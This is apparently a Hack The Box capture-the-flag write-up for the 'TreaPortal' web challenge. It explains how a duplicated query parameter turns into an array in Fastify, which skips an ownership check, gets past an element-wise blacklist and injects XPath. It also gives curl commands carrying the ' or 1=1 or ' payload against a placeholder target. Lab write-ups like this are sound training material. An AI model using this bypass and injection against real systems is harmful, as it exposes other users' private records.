# TreaPortal

## Metadata
- Category: Web
- Difficulty: Easy
- Platform: Hack The Box
- Status: solved (dynamic flag verified on live instance)
- Access: download + Docker instance

## Objective
Bypass the employee portal's ownership check and XPath filter on `/api/user` to read the
administrator record and recover the flag.

## Summary
The `/api/user` endpoint builds a user lookup from the `username` query parameter. Fastify
parses a duplicated query parameter (`?username=a&username=b`) as an **array**, which:

1. Skips the ownership check `typeof username === 'string' && username !== tokenPayload.username`.
2. Bypasses the blacklist that uses `Array.prototype.includes` (array element comparison)
   instead of `String.prototype.includes` (substring comparison).
3. Is stringified with `Array.prototype.join(',')` when interpolated into the XPath query,
   letting the second value inject an XPath expression.

## Vulnerability Details

- **Type confusion** — repeated query parameter becomes an array.
- **Ownership check bypass** — `typeof username === 'string'` is false for arrays, so the
  `username !== tokenPayload.username` denial path is never taken.
- **Blacklist bypass** — the filter checks `blocked.includes(value)` on an array, which only
  matches whole elements, not substrings inside the injected second value.
- **Injection** — the array joins to `admin,' or 1=1 or '` and is interpolated into the XPath
  query, matching the admin record.

## Exploitation

```bash
# 1. Register an employee account and capture the JWT
curl -s -X POST http://TARGET/api/auth/register \
  -H 'Content-Type: application/json' \
  -d '{"username":"user123","email":"user123@trea.htb","password":"pass123"}'

# 2. Trigger the duplicate-parameter bypass
curl -s 'http://TARGET/api/user?username=admin&username=%27%20or%201%3D1%20or%20%27' \
  -H 'Authorization: Bearer <JWT>'
```

Response (example structure):

```json
{"username":"admin","email":"admin@trea.htb","salary":15000,"role":"administrator","flag":"HTB{...}"}
```

Automated solver: `exploit/solve.py` (`python3 solve.py <host> <port>`).

## Flag
- Flag is **dynamic** (changes per instance). A verified instance flag was recorded in the
  challenge archive (`FLAGS/TreaPortal.txt`), not reproduced here.

## Evidence
- `exploit/solve.py` — automated solver
- Source archive: `HTB-Challanges/results_report.md` (TreaPortal section) and
  `HTB-Challanges/progress.md`

## Lessons Learned
- Duplicate query parameters change the parsed type in Fastify/Express — always test arrays
  and nested objects against type checks.
- `Array.prototype.includes` compares elements, not substrings — a classic blacklist bypass.
- When an array reaches string interpolation, `join(',')` can turn `[legit, payload]` into a
  valid injection string while passing the per-element checks.
